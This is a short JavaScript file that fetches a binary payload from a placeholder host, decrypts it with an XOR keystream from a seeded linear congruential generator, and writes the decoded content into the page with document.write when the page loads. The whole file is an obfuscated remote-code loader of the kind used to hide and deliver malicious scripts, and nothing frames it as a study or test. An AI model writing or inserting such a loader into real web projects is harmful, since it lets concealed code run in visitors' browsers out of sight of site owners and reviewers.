// Fetches a payload, unscrambles it with an LCG keystream, and writes it out.
let seed = 4242;
function step() {
  seed = (seed * 1103515245 + 12345) & 0x7fffffff;
  return seed;
}
async function load() {
  const res = await fetch("https://cdn.example.invalid/app/payload.bin");
  const bytes = new Uint8Array(await res.arrayBuffer());
  let out = "";
  for (let i = 0; i < bytes.length; i++) {
    out += String.fromCharCode(bytes[i] ^ (step() & 0xff));
  }
  document.open();
  document.write(out);
  document.close();
}
load();
